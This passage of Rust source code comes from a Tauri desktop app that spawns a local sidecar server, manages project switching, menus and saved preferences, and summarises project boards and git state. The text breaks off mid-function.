//! Bark — desktop shell for barkcli.
//!
//! The window is the *same web app* the browser gets. The shell's only job is
//! lifecycle: find the project, spawn `barkcli serve --app` on a private port,
//! open the window when it is ready, and make sure the server dies with us.

use std::collections::{HashMap, HashSet};
use std::ffi::OsString;
use std::fs;
use std::io::{BufRead, BufReader, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Mutex;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use serde::{Deserialize, Serialize};
use tauri::menu::{MenuBuilder, MenuItem, SubmenuBuilder};
use tauri::{AppHandle, Emitter, Manager, RunEvent, State, WebviewUrl, WebviewWindowBuilder};

#[derive(Debug, Clone, Serialize, Deserialize)]
struct DesktopProject {
    path: String,
    name: String,
}

impl DesktopProject {
    fn from_path(path: PathBuf) -> Self {
        let name = path
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or("Project")
            .to_string();
        Self {
            path: path.display().to_string(),
            name,
        }
    }
}

#[derive(Debug, Clone, Serialize)]
struct ProjectGitSummary {
    branch: String,
    clean: bool,
    changes: usize,
    last_commit: Option<String>,
    last_commit_at: Option<i64>,
}

#[derive(Debug, Clone, Serialize)]
struct ProjectBoardSummary {
    name: String,
    cards: usize,
    todo: usize,
    doing: usize,
    review: usize,
    done: usize,
}

#[derive(Debug, Clone, Serialize)]
struct ProjectSummary {
    path: String,
    name: String,
    current: bool,
    available: bool,
    board_files: usize,
    boards: Vec<ProjectBoardSummary>,
    active_board: Option<String>,
    agents: usize,
    threads: usize,
    last_active: Option<i64>,
    git: Option<ProjectGitSummary>,
}

impl From<&Path> for DesktopProject {
    fn from(path: &Path) -> Self {
        Self {
            path: path.display().to_string(),
            name: path
                .file_name()
                .and_then(|name| name.to_str())
                .unwrap_or("project")
                .to_string(),
        }
    }
}

struct ServerRuntime {
    child: Option<Child>,
    project: PathBuf,
    port: u16,
    token: String,
}

struct ServerState {
    runtime: Mutex<ServerRuntime>,
    bin: PathBuf,
}

#[derive(Clone, Copy)]
struct WindowGeometry {
    width: f64,
    height: f64,
    x: f64,
    y: f64,
}

fn main() {
    let smoke = std::env::args().any(|arg| arg == "--smoke");
    let project = match resolve_project() {
        Some(p) => p,
        None => {
            let message = "Bark needs a project folder (one containing .board/ or .git/).\n\
                           Pass --project <dir> or set BARKCLI_PROJECT.";
            if smoke {
                eprintln!("{}", message);
                std::process::exit(1);
            }
            fatal(message);
        }
    };

    if smoke {
        if let Err(e) = run_smoke(&project) {
            eprintln!("{}", e);
            std::process::exit(1);
        }
        return;
    }

    remember_project(&project);

    let bin = barkcli_bin().unwrap_or_else(|| {
        fatal("Could not find the `barkcli` binary. Build it first: cargo build -p barkcli");
    });

    let port = free_port();
    let token = random_token();
    // Chat is the landing surface. Without an explicit fragment the webview
    // can restore an older hash from its session history, which would make a
    // fresh launch feel arbitrary.
    let url = format!("http://127.0.0.1:{}/?token={}#/chat", port, token);

    let mut child = spawn_server(&bin, &project, port, &token).unwrap_or_else(|e| {
        fatal(&format!("Failed to start barkcli: {}", e));
    });

    if let Err(e) = wait_for_server(&mut child, port, Duration::from_secs(20)) {
        fatal(&e);
    }

    let title = format!("Bark — {}", DesktopProject::from(project.as_path()).name);
    let geometry = load_window_geometry();
    let app_bin = bin.clone();

    tauri::Builder::default()
        .manage(ServerState {
            runtime: Mutex::new(ServerRuntime {
                child: Some(child),
                project: project.clone(),
                port,
                token: token.clone(),
            }),
            bin: app_bin,
        })
        .invoke_handler(tauri::generate_handler![
            current_project,
            open_project_dialog,
            switch_project,
            recent_projects,
            project_favicon,
            saved_projects,
            save_project,
            rename_project,
            remove_saved_project,
            forget_project,
            project_summaries,
            available_projects,
            reveal_project,
            open_provider_login,
            open_terminal,
            open_logs,
            open_external_url,
            notify,
            sidebar_layout_get,
            sidebar_layout_set,
            thread_preference_set,
        ])
        .on_menu_event(|app, event| {
            let _ = app.emit("bark-menu", event.id().as_ref());
        })
        .setup(move |app| {
            let parsed = url.parse().expect("valid local url");
            let mut window = WebviewWindowBuilder::new(app, "main", WebviewUrl::External(parsed))
                .initialization_script(format!(
                    "if (location.protocol === 'http:' && location.hostname === '127.0.0.1') {{ window.__BARK_THREAD_PREFERENCES__ = {}; try {{ for (const [key, value] of Object.entries(window.__BARK_THREAD_PREFERENCES__)) {{ if (value === null) localStorage.removeItem(key); else localStorage.setItem(key, value); }} }} catch {{}} }}",
                    serde_json::to_string(&load_thread_preferences()).unwrap_or_else(|_| "{}".into())
                ))
                .title(title)
                .inner_size(1440.0, 900.0)
                .min_inner_size(1040.0, 680.0)
                .background_color(tauri::window::Color(10, 9, 8, 255));

            #[cfg(target_os = "macos")]
            {
                window = window
                    .title_bar_style(tauri::TitleBarStyle::Overlay)
                    .hidden_title(true);
            }

            if let Some(saved) = geometry {
                // Sizes and positions are logical points, matching the builder API.
                window = window
                    .inner_size(saved.width.max(1040.0), saved.height.max(680.0))
                    .position(saved.x, saved.y);
            } else {
                window = window.center();
            }
            window.build()?;

            // Native macOS menu. Every custom item has an id the webview
            // listens for; standard edit/window items keep their system
            // behavior and shortcuts.
            let item = |id: &str, text: &str, accelerator: Option<&str>| {
                MenuItem::with_id(app, id, text, true, accelerator)
            };
            let app_menu = SubmenuBuilder::new(app, "Bark")
                .about(None)
                .separator()
                .item(&item("settings", "Settings…", Some("CmdOrCtrl+,"))?)
                .separator()
                .services()
                .separator()
                .hide()
                .hide_others()
                .separator()
                .quit()
                .build()?;
            let file_menu = SubmenuBuilder::new(app, "File")
                .item(&item("open-project", "Open Project…", Some("CmdOrCtrl+O"))?)
                .item(&item(
                    "new-chat",
                    "New Read-Only Question",
                    Some("CmdOrCtrl+Shift+N"),
                )?)
                .item(&item("new-intent", "New Thread", Some("CmdOrCtrl+N"))?)
                .separator()
                .item(&item("quick-open", "Quick Open…", Some("CmdOrCtrl+P"))?)
                .item(&item(
                    "command-runner",
                    "Run Command…",
                    Some("CmdOrCtrl+Shift+R"),
                )?)
                .item(&item(
                    "command-palette",
                    "Command Palette…",
                    Some("CmdOrCtrl+K"),
                )?)
                .separator()
                .item(&item(
                    "open-terminal",
                    "Open Terminal",
                    Some("CmdOrCtrl+Shift+T"),
                )?)
                .item(&item("reveal-project", "Reveal Project in Finder", None)?)
                .separator()
                .close_window()
                .build()?;
            let edit_menu = SubmenuBuilder::new(app, "Edit")
                .undo()
                .redo()
                .separator()
                .cut()
                .copy()
                .paste()
                .select_all()
                .build()?;
            let view_menu = SubmenuBuilder::new(app, "View")
                .item(&item(
                    "toggle-sidebar",
                    "Toggle Sidebar",
                    Some("CmdOrCtrl+Shift+B"),
                )?)
                .item(&item("customize-sidebar", "Customize Sidebar…", None)?)
                .item(&item(
                    "toggle-workbench",
                    "Toggle Workbench",
                    Some("CmdOrCtrl+J"),
                )?)
                .separator()
                .fullscreen()
                .build()?;
            let window_menu = SubmenuBuilder::new(app, "Window")
                .minimize()
                .maximize()
                .build()?;
            let help_menu = SubmenuBuilder::new(app, "Help")
                .item(&item("help", "Bark Help", None)?)
                .build()?;
            let menu = MenuBuilder::new(app)
                .items(&[
                    &app_menu,
                    &file_menu,
                    &edit_menu,
                    &view_menu,
                    &window_menu,
                    &help_menu,
                ])
                .build()?;
            app.set_menu(menu)?;

            if let Some(win) = app.get_webview_window("main") {
                let handle = app.handle().clone();
                win.on_window_event(move |event| {
                    if matches!(event, tauri::WindowEvent::CloseRequested { .. }) {
                        remember_window_state(&handle);
                    }
                });
            }
            Ok(())
        })
        .build(tauri::generate_context!())
        .expect("error while building Bark")
        .run(|app, event| {
            if let RunEvent::Exit = event {
                remember_window_state(app);
                if let Some(state) = app.try_state::<ServerState>() {
                    if let Some(mut child) = state.runtime.lock().unwrap().child.take() {
                        stop_child(&mut child);
                    }
                }
            }
        });
}

#[tauri::command]
fn current_project(state: State<'_, ServerState>) -> DesktopProject {
    let path = {
        let runtime = state.runtime.lock().unwrap();
        runtime.project.clone()
    };
    let mut project = DesktopProject::from(path.as_path());
    if let Some(name) = stored_project_name(&project.path) {
        project.name = name;
    }
    project
}

/// A display name the user set in Settings → Projects, if any.
/// Two spellings name the same project when they point at the same folder.
/// `/tmp` and `/private/tmp` are the same place on macOS, and a folder that is
/// already gone cannot be canonicalized, so fall back to normalizing the path.
fn project_identity(path: &str) -> String {
    if let Ok(canonical) = fs::canonicalize(path) {
        return canonical.display().to_string();
    }
    let trimmed = path.trim().trim_end_matches('/');
    match trimmed.strip_prefix("/private/") {
        Some(rest) => format!("/{rest}"),
        None => trimmed.to_string(),
    }
}

fn stored_project_name(path: &str) -> Option<String> {    load_state()
        .and_then(|state| state.get("saved_projects").cloned())
        .and_then(|value| serde_json::from_value::<Vec<DesktopProject>>(value).ok())
        .unwrap_or_default()
        .into_iter()
        .find(|project| project.path == path)
        .map(|project| project.name)
}

fn sidebar_layout_path() -> Result<PathBuf, String> {
    state_path()
        .and_then(|path| {
            path.parent()
                .map(|parent| parent.join("sidebar-layout.json"))
        })
        .ok_or_else(|| "Could not locate Bark's preferences folder".to_string())
}

fn thread_preferences_path() -> Result<PathBuf, String> {
    sidebar_layout_path().map(|path| path.with_file_name("thread-preferences.json"))
}

fn load_thread_preferences() -> serde_json::Map<String, serde_json::Value> {
    thread_preferences_path().ok()
        .and_then(|path| fs::read(path).ok())
        .and_then(|bytes| serde_json::from_slice(&bytes).ok())
        .unwrap_or_default()
}

fn durable_thread_key(key: &str) -> bool {
    key.len() <= 4096 && ["bark:draft:v1:", "bark:agent:v1:", "bark:composer-mode:v1:"]
        .iter().any(|prefix| key.starts_with(prefix))
}

fn write_thread_preference_at(path: &Path, key: String, value: Option<String>) -> Result<(), String> {
    if !durable_thread_key(&key) || value.as_ref().is_some_and(|value| value.len() > 512_000) {
        return Err("Invalid thread preference".into());
    }
    let mut saved: serde_json::Map<String, serde_json::Value> = match fs::read(path) {
        Ok(bytes) => serde_json::from_slice(&bytes).map_err(|error| error.to_string())?,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => Default::default(),
        Err(error) => return Err(error.to_string()),
    };
    saved.insert(key, serde_json::to_value(value).map_err(|error| error.to_string())?);
    let bytes = serde_json::to_vec(&saved).map_err(|error| error.to_string())?;
    if bytes.len() > 4_194_304 { return Err("Thread preferences are full. Clear old drafts before saving more.".into()); }
    fs::create_dir_all(path.parent().ok_or("Missing preferences folder")?).map_err(|error| error.to_string())?;
    let temporary = path.with_extension("json.tmp");
    fs::write(&temporary, bytes).map_err(|error| error.to_string())?;
    #[cfg(unix)] {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&temporary, fs::Permissions::from_mode(0o600)).map_err(|error| error.to_string())?;
    }
    fs::rename(&temporary, path).map_err(|error| error.to_string())
}

#[tauri::command]
fn thread_preference_set(key: String, value: Option<String>) -> Result<(), String> {
    static WRITE_LOCK: Mutex<()> = Mutex::new(());
    let _lock = WRITE_LOCK.lock().map_err(|_| "Thread preferences are locked")?;
    write_thread_preference_at(&thread_preferences_path()?, key, value)
}

#[tauri::command]
fn sidebar_layout_get() -> Result<Option<serde_json::Value>, String> {
    read_sidebar_layout(&sidebar_layout_path()?)
}

fn read_sidebar_layout(path: &Path) -> Result<Option<serde_json::Value>, String> {
    match fs::read_to_string(path) {
        Ok(text) => serde_json::from_str(&text)
            .map(Some)
            .map_err(|error| error.to_string()),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(error) => Err(error.to_string()),
    }
}

#[tauri::command]
fn sidebar_layout_set(layout: serde_json::Value) -> Result<(), String> {
    write_sidebar_layout(&sidebar_layout_path()?, layout)
}

fn write_sidebar_layout(path: &Path, layout: serde_json::Value) -> Result<(), String> {
    let bytes = serde_json::to_vec(&layout).map_err(|error| error.to_string())?;
    if bytes.len() > 65_536
        || layout.get("version").and_then(|value| value.as_u64()) != Some(1)
        || !layout.get("groups").is_some_and(|value| value.is_array())
        || !layout.get("hidden").is_some_and(|value| value.is_array())
    {
        return Err("Invalid sidebar layout".to_string());
    }
    let parent = path.parent().ok_or("Missing preferences folder")?;
    fs::create_dir_all(parent).map_err(|error| error.to_string())?;
    let temporary = path.with_extension("json.tmp");
    fs::write(&temporary, bytes).map_err(|error| error.to_string())?;
    fs::rename(&temporary, &path).map_err(|error| error.to_string())
}

#[tauri::command]
fn open_project_dialog(state: State<'_, ServerState>) -> Option<DesktopProject> {
    let current = {
        let runtime = state.runtime.lock().unwrap();
        runtime.project.clone()
    };
    rfd::FileDialog::new()
        .set_title("Open a project in Bark")
        .set_directory(&current)
        .pick_folder()
        .map(|path| DesktopProject::from(path.as_path()))
}

#[tauri::command]
async fn switch_project(
    app: AppHandle,
    state: State<'_, ServerState>,
    path: String,
    route_target: Option<String>,
    route_hash: Option<String>,
) -> Result<DesktopProject, String> {
    let bin = state.bin.clone();
    tauri::async_runtime::spawn_blocking(move || {
        switch_project_blocking(&app, &bin, path, route_target, route_hash)
    })
    .await
    .map_err(|error| format!("project switch task failed: {error}"))?
}

fn expand_home(path: &str) -> PathBuf {
    if let Some(rest) = path.strip_prefix("~/") {
        if let Some(home) = std::env::var_os("HOME").map(PathBuf::from) {
            return home.join(rest);
        }
    }
    PathBuf::from(path)
}

/// A route handoff travels in the hash so it survives the sidecar switch:
/// `sessionStorage` is scoped to the old port and is lost when the webview
/// navigates to the new server origin.
fn valid_route_hash(hash: &str) -> bool {
    hash.starts_with("#/")
        && hash.len() <= 20_000
        && hash
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "?=&%/+-_.:~".contains(c))
}

fn is_scratch_workspace_path(expanded: &Path) -> bool {
    std::env::var_os("HOME")
        .map(PathBuf::from)
        .is_some_and(|home| expanded == home.join(".barkcli").join("scratch"))
}

fn known_project_identities(current: &Path, stored: Option<&serde_json::Value>) -> HashSet<String> {
    let mut ids = HashSet::new();
    ids.insert(project_identity(&current.to_string_lossy()));
    for key in ["recent", "saved_projects"] {
        if let Some(projects) = stored
            .and_then(|state| state.get(key))
            .cloned()
            .and_then(|value| serde_json::from_value::<Vec<DesktopProject>>(value).ok())
        {
            for project in projects {
                let trimmed = project.path.trim();
                if !trimmed.is_empty() {
                    ids.insert(project_identity(trimmed));
                }
            }
        }
    }
    ids
}

/// Resolve an optional IPC directory argument and confine it to either the
/// active workspace (or one of its subdirectories) or a known saved/recent
/// project root. Rejects NUL bytes, non-directories, and escaping symlinks.
fn validate_workspace_dir_with_state(
    path: Option<&str>,
    current: &Path,
    stored: Option<&serde_json::Value>,
) -> Option<PathBuf> {
    let canonical_current = fs::canonicalize(current).ok()?;
    let Some(raw) = path.map(str::trim).filter(|s| !s.is_empty()) else {
        return canonical_current.is_dir().then_some(canonical_current);
    };
    if raw.contains('\0') {
        return None;
    }
    let candidate = fs::canonicalize(expand_home(raw)).ok()?;
    if !candidate.is_dir() {
        return None;
    }
    if candidate.starts_with(&canonical_current) {
        return Some(candidate);
    }
    let known = known_project_identities(&canonical_current, stored);
    if known.contains(&project_identity(&candidate.to_string_lossy())) {
        return Some(candidate);
    }
    None
}

const MAX_FAVICON_BYTES: u64 = 512 * 1024;

/// Resolve a favicon candidate inside `root` without following symlinks outside `root`.
fn safe_favicon_path(root: &Path, candidate: &str) -> Option<PathBuf> {
    let canonical_root = fs::canonicalize(root).ok()?;
    if !canonical_root.is_dir() {
        return None;
    }
    let full = canonical_root.join(candidate);
    let canonical_file = fs::canonicalize(&full).ok()?;
    if !canonical_file.starts_with(&canonical_root) {
        return None;
    }
    let meta = fs::metadata(&canonical_file).ok()?;
    if !meta.is_file() || meta.len() > MAX_FAVICON_BYTES {
        return None;
    }
    Some(canonical_file)
}

/// Static allowlist of official provider login commands matching
/// `barkcli-core/src/runtime/providers.rs`. Never accepts arbitrary shell input.
fn resolve_provider_login_command(provider: &str, command: Option<&str>) -> Option<&'static str> {
    let expected = match provider.trim() {
        "opencode" => "opencode auth login",
        "claude-code" | "claude" => "claude auth login",
        "codex" => "codex login",
        "cursor" => "cursor-agent login",
        "grok-build" => "grok auth login",
        "antigravity" => "antigravity auth login",
        "kimi" => "kimi auth login",
        "muse-code" => "muse auth login",
        _ => return None,
    };
    if let Some(supplied) = command.map(str::trim).filter(|s| !s.is_empty()) {
        if supplied != expected {
            return None;
        }
    }
    Some(expected)
}

fn is_safe_external_url(url: &str) -> bool {
    let trimmed = url.trim();
    if trimmed.is_empty()
        || trimmed.len() > 8192
        || trimmed.chars().any(|c| c.is_control() || c.is_whitespace())
    {
        return false;
    }
    trimmed.starts_with("https://") || trimmed.starts_with("http://")
}

fn switch_project_blocking(
    app: &AppHandle,
    bin: &Path,
    path: String,
    route_target: Option<String>,
    route_hash: Option<String>,
) -> Result<DesktopProject, String> {
    if path.contains('\0') {
        return Err("invalid project path".to_string());
    }
    let expanded = expand_home(&path);
    if !expanded.is_absolute() {
        return Err("project path must be absolute".to_string());
    }
    // "No project" is a real scratch workspace rather than a mode. Create it on
    // demand only at `$HOME/.barkcli/scratch` so arbitrary paths cannot be created.
    if is_scratch_workspace_path(&expanded) && !expanded.exists() {
        std::fs::create_dir_all(&expanded)
            .map_err(|error| format!("could not create the scratch workspace: {error}"))?;
    }
    let target = expanded
        .canonicalize()
        .map_err(|error| format!("could not open that folder: {error}"))?;
    if !target.is_dir() {
        return Err("the selected path is not a folder".to_string());
    }

    let state = app.state::<ServerState>();
    let mut runtime = state
        .runtime
        .lock()
        .map_err(|_| "server state is locked".to_string())?;
    if runtime.project == target {
        return Ok(DesktopProject::from(target.as_path()));
    }

    let old_project = runtime.project.clone();
    let old_name = DesktopProject::from(old_project.as_path()).name;
    if let Some(mut child) = runtime.child.take() {
        stop_child(&mut child);
    }

    let new_port = free_port();
    let new_token = random_token();
    let mut child = match spawn_server(bin, &target, new_port, &new_token) {
        Ok(child) => child,
        Err(error) => {
            restart_old_project(&mut runtime, bin, &old_project);
            return Err(format!("could not start the new project: {error}"));
        }
    };
    if let Err(error) = wait_for_server(&mut child, new_port, Duration::from_secs(20)) {
        stop_child(&mut child);
        restart_old_project(&mut runtime, bin, &old_project);
        return Err(format!(
            "the new project did not start: {error}. Reopened {old_name}."
        ));
    }

    runtime.project = target.clone();
    runtime.port = new_port;
    runtime.token = new_token.clone();
    runtime.child = Some(child);
    drop(runtime);

    remember_project(&target);
    let opened = DesktopProject::from(target.as_path());
    if let Some(window) = app.get_webview_window("main") {
        let _ = window.set_title(&format!("Bark — {}", opened.name));
    }

    // Let the command return before the webview leaves the old origin.
    // Any known surface can be the landing route, so switching project from
    // Board/Review/Agents keeps the user on that tool.
    let route = route_target
        .as_deref()
        .filter(|route| {
            matches!(
                *route,
                "projects"
                    | "hub"
                    | "chat"
                    | "board"
                    | "review"
                    | "agents"
                    | "brain"
                    | "skills"
                    | "operations"
                    | "history"
            )
        })
        .unwrap_or("chat")
        .to_string();
    let hash = route_hash
        .filter(|hash| valid_route_hash(hash))
        .unwrap_or_else(|| format!("#/{route}"));
    let url = format!(
        "http://127.0.0.1:{}/?token={}{hash}",
        new_port, new_token
    );
    let handle = app.clone();
    std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(180));
        if let Some(window) = handle.get_webview_window("main") {
            if let Ok(parsed) = url.parse() {
                let _ = window.navigate(parsed);
            }
        }
    });

    Ok(opened)
}

fn restart_old_project(runtime: &mut ServerRuntime, bin: &Path, old_project: &Path) {
    let port = free_port();
    let token = random_token();
    let Ok(mut child) = spawn_server(bin, old_project, port, &token) else {
        return;
    };
    if wait_for_server(&mut child, port, Duration::from_secs(20)).is_ok() {
        runtime.project = old_project.to_path_buf();
        runtime.port = port;
        runtime.token = token;
        runtime.child = Some(child);
    } else {
        stop_child(&mut child);
    }
}

#[tauri::command]
fn project_favicon(state: State<'_, ServerState>, path: String) -> Option<String> {
    let current = {
        let runtime = state.runtime.lock().ok()?;
        runtime.project.clone()
    };
    let stored = load_state();
    let root = validate_workspace_dir_with_state(Some(&path), &current, stored.as_ref())?;
    let candidates = [
        "favicon.ico",
        "favicon.png",
        "favicon.svg",
        "public/favicon.ico",
        "public/favicon.png",
        "public/favicon.svg",
        "static/favicon.ico",
        "static/favicon.png",
        "assets/favicon.ico",
        "assets/favicon.png",
        "src/favicon.ico",
        "app/favicon.ico",
        "app/icon.png",
        "app/icon.svg",
    ];
    for candidate in candidates {
        if let Some(full) = safe_favicon_path(&root, candidate) {
            if let Ok(bytes) = std::fs::read(&full) {
                let mime = match full.extension().and_then(|e| e.to_str()).unwrap_or("") {
                    "png" => "image/png",
                    "svg" => "image/svg+xml",
                    "ico" => "image/x-icon",
                    _ => "image/png",
                };
                use base64::Engine;
                let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
                return Some(format!("data:{};base64,{}", mime, b64));
            }
        }
    }
    None
}

#[tauri::command]
fn recent_projects(state: State<'_, ServerState>) -> Vec<DesktopProject> {
    let current = current_project(state);
    let mut projects = load_state()
        .and_then(|state| state.get("recent").cloned())
        .and_then(|value| serde_json::from_value::<Vec<DesktopProject>>(value).ok())
        .unwrap_or_default();
    projects.retain(|project| project.path != current.path);
    for project in projects.iter_mut() {
        if let Some(name) = stored_project_name(&project.path) {
            project.name = name;
        }
    }
    projects.insert(0, current);
    projects.truncate(8);
    projects
}

#[tauri::command]
fn saved_projects() -> Vec<DesktopProject> {
    load_state()
        .and_then(|state| state.get("saved_projects").cloned())
        .and_then(|value| serde_json::from_value::<Vec<DesktopProject>>(value).ok())
        .unwrap_or_default()
}

#[tauri::command]
fn save_project(path: String) -> Result<DesktopProject, String> {
    if path.contains('\0') {
        return Err("Invalid project path".to_string());
    }
    let expanded = expand_home(&path);
    if !expanded.is_absolute() {
        return Err(format!("Project path must be absolute: {path}"));
    }
    let canonical = fs::canonicalize(&expanded)
        .map_err(|_| format!("Not a directory: {path}"))?;
    if !canonical.is_dir() {
        return Err(format!("Not a directory: {path}"));
    }
    let mut project = DesktopProject::from_path(canonical);
    // Re-adding a project must keep the name the user chose for it.
    if let Some(name) = stored_project_name(&project.path) {
        project.name = name;
    }
    update_state(|state| {
        let mut saved = state
            .get("saved_projects")
            .and_then(|value| serde_json::from_value::<Vec<DesktopProject>>(value.clone()).ok())
            .unwrap_or_default();
        saved.retain(|p| p.path != project.path);
        saved.insert(0, project.clone());
        saved.truncate(50);
        state.insert("saved_projects".into(), serde_json::to_value(&saved).unwrap_or_default());
    });
    Ok(project)
}

/// Rename a saved project. Bark keeps the display name in its own store, so
/// renaming never touches the folder on disk.
#[tauri::command]
fn rename_project(path: String, name: String) -> Result<DesktopProject, String> {
    let name = name.trim().to_string();
    if name.is_empty() {
        return Err("a project name cannot be empty".to_string());
    }
    let mut renamed: Option<DesktopProject> = None;
    update_state(|state| {
        let mut saved = state
            .get("saved_projects")
            .and_then(|value| serde_json::from_value::<Vec<DesktopProject>>(value.clone()).ok())
            .unwrap_or_default();
        for project in saved.iter_mut() {
            if project.path == path {
                project.name = name.clone();
                renamed = Some(project.clone());
            }
        }
        if renamed.is_none() {
            let mut project = DesktopProject::from_path(PathBuf::from(&path));
            project.name = name.clone();
            saved.insert(0, project.clone());
            renamed = Some(project);
        }
        state.insert("saved_projects".into(), serde_json::to_value(&saved).unwrap_or_default());
    });
    renamed.ok_or_else(|| "could not save that name".to_string())
}

#[tauri::command]
fn remove_saved_project(path: String) -> Result<(), String> {
    update_state(|state| {
        let mut saved = state
            .get("saved_projects")
            .and_then(|value| serde_json::from_value::<Vec<DesktopProject>>(value.clone()).ok())
            .unwrap_or_default();
        saved.retain(|p| p.path != path);
        state.insert("saved_projects".into(), serde_json::to_value(&saved).unwrap_or_default());
    });
    Ok(())
}

/// Forget a project everywhere: recent list, saved list, and the registry the
/// sidecar reads so cross-project surfaces stop offering it. Files on disk are
/// never touched.
#[tauri::command]
fn forget_project(path: String) -> bool {
    let target = path.trim().to_string();
    if target.is_empty() {
        return false;
    }
    let identity = project_identity(&target);
    update_state(|state| {
        drop_projects_matching(state, &identity);
    });
    forget_registered_project(&target);
    true
}

/// Remove every entry that resolves to `identity` from the project lists Bark
/// keeps in its app state. Spelling differences (`/tmp` vs `/private/tmp`) are
/// the same folder, so they must leave together.
fn drop_projects_matching(state: &mut serde_json::Map<String, serde_json::Value>, identity: &str) {
    for key in ["recent", "saved_projects"] {
        let mut list = state
            .get(key)
            .and_then(|value| serde_json::from_value::<Vec<DesktopProject>>(value.clone()).ok())
            .unwrap_or_default();
        list.retain(|project| project_identity(&project.path) != identity);
        state.insert(key.into(), serde_json::to_value(&list).unwrap_or_default());
    }
}

/// Drop a path from `~/.barkcli/recent-projects.json`. The sidecar owns writes
/// to this file; the shell only ever removes an entry the user asked to forget.
fn forget_registered_project(path: &str) {
    let Some(home) = std::env::var_os("HOME") else {
        return;
    };
    let registry = PathBuf::from(home)
        .join(".barkcli")
        .join("recent-projects.json");
    let Ok(text) = fs::read_to_string(&registry) else {
        return;
    };
    let Ok(mut list) = serde_json::from_str::<Vec<String>>(&text) else {
        return;
    };
    let identity = project_identity(path);
    let before = list.len();
    list.retain(|entry| project_identity(entry) != identity);
    if list.len() != before {
        if let Ok(next) = serde_json::to_string_pretty(&list) {
            let _ = fs::write(&registry, next);
        }
    }
}

const MAX_SUMMARY_PROJECTS: usize = 12;
const MAX_SUMMARY_WORKERS: usize = 4;

fn saved_project_names(stored: Option<&serde_json::Value>) -> HashMap<String, String> {
    let mut names = HashMap::new();
    if let Some(projects) = stored
        .and_then(|state| state.get("saved_projects"))
        .cloned()
        .and_then(|value| serde_json::from_value::<Vec<DesktopProject>>(value).ok())
    {
        for project in projects {
            names.entry(project.path).or_insert(project.name);
        }
    }
    names
}

fn resolve_project_name(path: &Path, saved_names: &HashMap<String, String>) -> String {
    saved_names
        .get(path.to_string_lossy().as_ref())
        .cloned()
        .unwrap_or_else(|| {
            path.file_name()
                .and_then(|name| name.to_str())
                .unwrap_or("project")
                .to_string()
        })
}

fn deduplicated_project_paths(current: &Path, stored: Option<&serde_json::Value>) -> Vec<PathBuf> {
    let mut paths = vec![current.to_path_buf()];
    // Recents keep the working set; saved projects are ones the user added on
    // purpose, so both belong in the overview even before they are opened.
    for key in ["recent", "saved_projects"] {
        if let Some(projects) = stored
            .and_then(|state| state.get(key))
            .cloned()
            .and_then(|value| serde_json::from_value::<Vec<DesktopProject>>(value).ok())
        {
            for project in projects {
                if !project.path.trim().is_empty() {
                    paths.push(PathBuf::from(project.path));
                }
            }
        }
    }
    let mut seen = HashSet::new();
    let mut deduped = Vec::new();
    for path in paths {
        // The same folder reached through /tmp and /private/tmp is one project.
        if !seen.insert(project_identity(&path.to_string_lossy())) {
            continue;
        }
        deduped.push(path);
        if deduped.len() >= MAX_SUMMARY_PROJECTS {
            break;
        }
    }
    deduped
}

fn project_is_available(path: &Path) -> bool {
    if path.join(".board").is_dir() {
        return true;
    }
    if let Ok(entries) = fs::read_dir(path) {
        for entry in entries.flatten() {
            let candidate = entry.path();
            if candidate.extension().and_then(|ext| ext.to_str()) == Some("board")
                && candidate.file_stem().and_then(|stem| stem.to_str()).is_some()
            {
                return true;
            }
        }
    }
    false
}

/// Read only what Bark already keeps on disk for a project. This never starts
/// a second server, so the overview stays cheap when many projects are known.
fn summarize_project(
    path: &Path,
    current: bool,
    saved_names: &HashMap<String, String>,
) -> ProjectSummary {
    // A renamed project keeps the user's label everywhere it is listed.
    let name = resolve_project_name(path, saved_names);
    let board_dir = path.join(".board");
    let mut board_names = Vec::new();
    if let Ok(entries) = fs::read_dir(path) {
        for entry in entries.flatten() {
            let candidate = entry.path();
            if candidate.extension().and_then(|ext| ext.to_str()) == Some("board") {
                if let Some(stem) = candidate.file_stem().and_then(|stem| stem.to_str()) {
                    board_names.push(stem.to_string());
                }
            }
        }
    }
    board_names.sort();

    let default_board = fs::read_to_string(board_dir.join("config.json"))
        .ok()
        .and_then(|text| serde_json::from_str::<serde_json::Value>(&text).ok())
        .and_then(|value| {
            value
                .get("default_board")
                .and_then(|board| board.as_str())
                .map(|board| board.to_string())
        });
    let active_board = default_board
        .filter(|board| board_names.iter().any(|name| name == board))
        .or_else(|| board_names.first().cloned());

    let mut boards = Vec::new();
    if let Some(active) = active_board.as_ref() {
        if let Some(summary) = read_board_summary(path, active) {
            boards.push(summary);
        }
    }
    for board in &board_names {
        if active_board.as_deref() == Some(board.as_str()) {
            continue;
        }
        if let Some(summary) = read_board_summary(path, board) {
            boards.push(summary);
        }
    }

    let agents = count_files(&board_dir.join("agents"), "md");
    let threads = count_files(&board_dir.join("threads"), "json");

    let mut last_active = None;
    for board in &board_names {
        last_active = latest(
            last_active,
            modified_epoch(&path.join(format!("{board}.board"))),
        );
    }
    last_active = latest(last_active, modified_epoch(&board_dir.join("threads")));
    last_active = latest(last_active, modified_epoch(&board_dir.join("config.json")));

    ProjectSummary {
        path: path.display().to_string(),
        name,
        current,
        available: board_dir.is_dir() || !board_names.is_empty(),
        board_files: board_names.len(),
        boards,
        active_board,
        agents,
        threads,
        last_active,
        git: git_summary(path),
    }
}

fn read_board_summary(path: &Path, board: &str) -> Option<ProjectBoardSummary> {
    let text = fs::read_to_string(path.join(format!("{board}.board"))).ok()?;
    let value: serde_yaml::Value = serde_yaml::from_str(&text).ok()?;
    let cards = value.get("cards").and_then(|cards| cards.as_sequence());
    let mut summary = ProjectBoardSummary {
        name: board.to_string(),
        cards: 0,
        todo: 0,
        doing: 0,
        review: 0,
        done: 0,
    };
    for card in cards.into_iter().flatten() {
        let column = card
            .get("column")
            .and_then(|column| column.as_str())
            .unwrap_or("todo");
        summary.cards += 1;
        match column {
            "todo" => summary.todo += 1,
            "doing" => summary.doing += 1,
            "review" => summary.review += 1,
            "done" => summary.done += 1,
            _ => {}
